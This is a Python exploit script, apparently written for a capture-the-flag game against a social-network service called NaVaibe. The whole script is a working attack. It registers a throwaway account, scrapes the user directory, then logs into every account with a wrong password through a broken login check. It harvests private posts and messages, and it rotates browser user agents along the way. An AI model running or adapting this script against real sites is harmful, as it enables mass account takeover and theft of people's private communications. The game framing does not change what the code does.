#!/usr/bin/env python3
"""
NaVaibe exploit: broken password verification.

The login accepts any password of at least six characters. We register a scout,
read the authenticated /people directory, then log in as every user with a
wrong password and read both:
  - private wall posts (the future post flag);
  - private messages (the message flag).

Usage:
  ./auth_bypass.py <host> [port] [pages]
"""

import random
import re
import string
import sys
from urllib.parse import urlparse

import requests
from bs4 import BeautifulSoup

DEFAULT_PORT = 3100
PAGES = 5
TIMEOUT = 10
FLAG_RE = r"(?:[A-Za-z0-9_]{2,32}\{[^}\n]{1,200}\}|[A-Z0-9]{31}=)"
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
]


def normalize_host(host):
    if not host.startswith("http"):
        host = f"http://{host}"
    parsed = urlparse(host)
    if parsed.port is None:
        host = f"{parsed.scheme}://{parsed.hostname}:{DEFAULT_PORT}"
    return host.rstrip("/")


BASE = normalize_host(sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1")


def rnd_string(length=12):
    alphabet = string.ascii_lowercase + string.digits
    return "".join(random.choice(alphabet) for _ in range(length))


def new_session():
    session = requests.Session()
    session.headers.update(
        {
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        }
    )
    return session


def get_csrf(html):
    soup = BeautifulSoup(html, "html.parser")
    meta = soup.find("meta", attrs={"name": "csrf-token"})
    if meta and meta.get("content"):
        return meta["content"]
    field = soup.find("input", attrs={"name": "authenticity_token"})
    return field["value"] if field and field.get("value") else None


def register(session, nickname, password):
    page = session.get(f"{BASE}/signup", timeout=TIMEOUT)
    page.raise_for_status()
    token = get_csrf(page.text)
    if not token:
        return False
    response = session.post(
        f"{BASE}/signup",
        data={
            "authenticity_token": token,
            "user[email]": f"{nickname}@navaibe.local",
            "user[nickname]": nickname,
            "user[password]": password,
            "user[password_confirmation]": password,
            "commit": "Зарегистрироваться",
        },
        timeout=TIMEOUT,
        allow_redirects=True,
    )
    return 'data-user-signed-in="true"' in response.text


def login(session, nickname, password):
    page = session.get(f"{BASE}/login", timeout=TIMEOUT)
    page.raise_for_status()
    token = get_csrf(page.text)
    if not token:
        return False
    response = session.post(
        f"{BASE}/login",
        data={
            "authenticity_token": token,
            "nickname": nickname,
            "password": password,
            "commit": "Войти",
        },
        timeout=TIMEOUT,
        allow_redirects=True,
    )
    return 'data-user-signed-in="true"' in response.text


def collect_nicknames(session):
    nicknames = []
    for page in range(1, PAGES + 1):
        response = session.get(f"{BASE}/people?page={page}", timeout=TIMEOUT)
        if response.status_code != 200:
            break
        soup = BeautifulSoup(response.text, "html.parser")
        cards = soup.select(".person-card")
        if not cards:
            break
        for card in cards:
            nickname = card.get("data-nickname")
            if nickname:
                nicknames.append(nickname)
    return nicknames


def read_user_flags(session):
    found = set()

    profile = session.get(f"{BASE}/profile", timeout=TIMEOUT)
    soup = BeautifulSoup(profile.text, "html.parser")
    for card in soup.select(".post-card"):
        if card.select_one(".badge--private") is None:
            continue
        link = card.select_one("a[href^='/posts/']")
        if not link:
            continue
        post = session.get(f"{BASE}{link['href']}", timeout=TIMEOUT)
        post_soup = BeautifulSoup(post.text, "html.parser")
        body = post_soup.select_one(".post-body")
        if body:
            found.update(re.findall(FLAG_RE, body.get_text(" ", strip=True)))

    messages = session.get(f"{BASE}/messages", timeout=TIMEOUT)
    message_soup = BeautifulSoup(messages.text, "html.parser")
    seen = set()
    for link in message_soup.select("a[href^='/messages/']"):
        href = link.get("href")
        if not href or href in seen:
            continue
        seen.add(href)
        message = session.get(f"{BASE}{href}", timeout=TIMEOUT)
        message_soup = BeautifulSoup(message.text, "html.parser")
        body = message_soup.select_one(".message-body")
        if body:
            found.update(re.findall(FLAG_RE, body.get_text(" ", strip=True)))

    return found


def main():
    scout = new_session()
    scout_nickname = rnd_string(12)
    if not register(scout, scout_nickname, rnd_string(14)):
        print("[-] Не удалось зарегистрировать scout", file=sys.stderr, flush=True)
        sys.exit(1)

    nicknames = collect_nicknames(scout)
    print(f"[*] Собрано ников: {len(nicknames)}", file=sys.stderr, flush=True)

    found = set()
    compromised = 0

    for nickname in nicknames:
        session = new_session()
        try:
            if not login(session, nickname, "wrongpass123"):
                continue
        except Exception:
            continue

        compromised += 1
        try:
            found |= read_user_flags(session)
        except Exception:
            continue

    print(f"[*] Аккаунтов захвачено: {compromised}/{len(nicknames)}", file=sys.stderr, flush=True)

    for flag in sorted(found):
        print(flag, flush=True)

    if not found:
        print("[-] Флаги не найдены. Попробуйте больше pages или другие ники.", file=sys.stderr, flush=True)


if __name__ == "__main__":
    main()
